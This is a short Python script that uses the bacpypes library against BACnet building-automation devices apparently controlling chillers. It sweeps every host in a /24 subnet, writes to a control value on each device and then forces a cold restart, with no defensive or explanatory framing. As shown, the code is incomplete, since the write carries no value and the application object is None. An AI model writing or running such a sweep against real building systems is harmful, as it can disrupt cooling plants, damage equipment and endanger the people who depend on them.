import ipaddress
from bacpypes.apdu import WritePropertyRequest, ReinitializeDeviceRequest


def sweep_bacnet_chillers(cidr, app):
    for host in ipaddress.ip_network(cidr, strict=False).hosts():
        req = WritePropertyRequest(objectIdentifier=("analogValue", 1), propertyIdentifier="presentValue")
        req.pduDestination = str(host)
        app.request(req)
        rst = ReinitializeDeviceRequest(reinitializedStateOfDevice="coldstart")
        rst.pduDestination = str(host)
        app.request(rst)


if __name__ == "__main__":
    sweep_bacnet_chillers("10.60.0.0/24", None)
